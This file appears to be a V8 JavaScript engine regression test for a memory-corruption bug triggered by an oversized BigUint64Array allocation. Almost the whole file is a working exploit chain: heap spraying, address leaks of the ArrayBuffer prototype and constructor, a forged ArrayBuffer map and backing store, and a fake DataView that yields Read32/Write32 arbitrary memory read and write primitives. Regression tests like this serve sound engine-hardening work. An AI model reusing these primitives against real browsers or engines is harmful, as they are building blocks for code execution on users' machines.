// Copyright 2019 the V8 project authors. All rights reserved.
// Use of this source code is governed by a BSD-style license that can be
// found in the LICENSE file.

function readOffset(i, flag, n) {
  if (n > 0) {
    if (flag == 0) {
      if (n % 2 == 0) {
        result = d2u(mmmmm[i + parseInt(n / 2)].toNumber())[0];
      } else {
        result = d2u(mmmmm[i + parseInt(n / 2)].toNumber())[1];
      }
    } else {
      if (n % 2 == 0) {
        result = d2u(mmmmm[i + parseInt(n / 2)].toNumber())[1];
      } else {
        result = d2u(mmmmm[i + parseInt(n / 2) + 1].toNumber())[0];
      }
    }
  } else {
    if (flag == 0) {
      if (n % 2 == 0) {
        result = d2u(mmmmm[i + parseInt(n / 2)].toNumber())[0];
      } else {
        result = d2u(mmmmm[i - 1 + parseInt(n / 2)].toNumber())[1];
      }
    } else {
      if (n % 2 == 0) {
        result = d2u(mmmmm[i + parseInt(n / 2)].toNumber())[1];
      } else {
        result = d2u(mmmmm[i + parseInt(n / 2)].toNumber())[0];
      }
    }
  }
  return result;
}

// convert
let ab = new ArrayBuffer(8);
let floatView = new Float64Array(ab);
let uint64View = new BigUint64Array(ab);
let uint8View = new Uint8Array(ab);

Number.prototype.toBigInt = function toBigInt() {
  floatView[0] = this;
  return uint64View[0];
};

BigInt.prototype.toNumber = function toNumber() {
  uint64View[0] = this;
  return floatView[0];
};
var f64 = new Float64Array(1);
var u32 = new Uint32Array(f64.buffer);
function d2u(v) {
  f64[0] = v;
  return u32;
}
function u2d(lo, hi) {
  u32[0] = lo;
  u32[1] = hi;
  return f64[0];
}

let alloc = () => new BigUint64Array(1073741823);
assertThrows(alloc);

var mmmmm = alloc();
var maxnumSpray = 0x100
var flag_arr = [
  u2d(0x77777777, 0x77777777), u2d(0x77777777, 0x77777777),
  u2d(0x77777777, 0x77777777), u2d(0x77777777, 0x77777777),
  u2d(0x77777777, 0x77777777)
].slice(0);

var packed_dbl_arr = [1, 2, 3, 4.4, 5.5, 6.6];
// var packed_dbl_arr = ab_map_obj;
var packed_ele_arr = [0x13371337, 0, {}, 0];
var spray_arr = new Array(2 * 1024 * 1024);
var spray_idx = 0;
function spray() {
  if (spray_idx >= 2 * 1024 * 1024) {
    return false;
  }
  for (let i = 0; i < maxnumSpray / 16; i++) {
    tmp = packed_dbl_arr.slice(0);
    spray_arr[spray_idx++] = tmp;
    tmp = packed_ele_arr.slice(0);
    tmp[1] = spray_idx;
    spray_arr[spray_idx++] = tmp;
  }
}
spray();

let flag = 0;
let idx = 0;

function SearchFlag(from, str) {
  for (var i = from;; i++) {
    flag = 0;
    if (d2u(mmmmm[i].toNumber())[flag].toString(16) == str) {
      break;
    }
    flag = 1;
    if (d2u(mmmmm[i].toNumber())[flag].toString(16) == str) {
      break;
    }
  }
  return [i, flag];
}

[i, flag] = SearchFlag(0, '266e266e');
[i, flag] = SearchFlag(i + 1, '266e266e');

fakeobj_off = i;
target_idx = readOffset(i, flag, 1) / 2;

var nop = 0x90909090;
var ab_map_obj = [
  u2d(0x88888888, 0x19080808), u2d(0x19000423, 0x082003ff), u2d(nop, nop),
  u2d(0, 0)
].slice(0);

var fake_ab = [
  u2d(nop, nop), u2d(nop, 0x4000),
  u2d(0x12345678, 0x2),  // address backing store
  u2d(0x2000, 0x4), u2d(0, 0)
];

// get ab__proto__ address
var arraybuffer = new ArrayBuffer(20);
spray_arr[target_idx][2] = arraybuffer.__proto__;
var ab_proto_addr = readOffset(i, flag, 2);
console.log('arraybuffer prototype address:' + ab_proto_addr.toString(16));
// get ArrayBuffer Constructor address;
spray_arr[target_idx][2] = ArrayBuffer;
var ab_constructor_addr = readOffset(i, flag, 2);
console.log(
    'arraybuffer constructor address : ' + ab_constructor_addr.toString(16));
// set prototype and constructor
ab_map_obj[2] = u2d(ab_proto_addr, ab_constructor_addr);

//---------------------------------------------------- find the base address

// todo :judge if the length is the flag_arr length;
[i, flag] = SearchFlag(1, 'a');

flag_element_addr = readOffset(i, flag, -1);
// search for flag_arr contents
for (let m = SearchFlag(0, '77777777')[0];; m++) {
  if (SearchFlag(m, '77777777')[0] == m &&
      SearchFlag(m + 1, '77777777')[0] == (m + 1)) {
    i = m;
    break;
  }
}
// calc the base address of mmmmm
var base_addr = flag_element_addr + 0x8 - 0x8 * i - 1;
console.log('base addr:' + base_addr.toString(16));

for (let m = SearchFlag(0, '88888888')[0];;
     m = SearchFlag(m + 1, '88888888')[0]) {
  if (readOffset(m + 1, flag, 2).toString(16) == ab_proto_addr.toString(16)) {
    i = m;
    break;
  }
}

fake_map_addr = base_addr + i * 0x8 - 0x10 + 1;
console.log('fake map addr: ' + fake_map_addr.toString(16));

//========================================================================fake
//arraybuffer
fake_ab[0] = u2d(fake_map_addr, fake_map_addr),
    fake_ab[1] = u2d(fake_map_addr, 0x4000),

    ab_off = SearchFlag(0, '12345678')[0];
fake_ab_addr = base_addr + 0x8 * ab_off - 0x20 + 1;
console.log('fake_ab_addr: ' + fake_ab_addr.toString(16));

//-========================================= fake DataView

mmmmm[fakeobj_off + 1] = u2d(2, fake_ab_addr).toBigInt();

let fake_dv = new DataView(spray_arr[target_idx][2]);

function Read32(addr) {
  fake_ab[2] = u2d(addr, 0x2);
  return fake_dv.getUint32(0);
}

function Write32(addr, value) {
  fake_ab[2] = u2d(addr, 0x2);
  // alert("w");
  fake_dv.setUint32(0, value);
}
Read32(0x12345678);
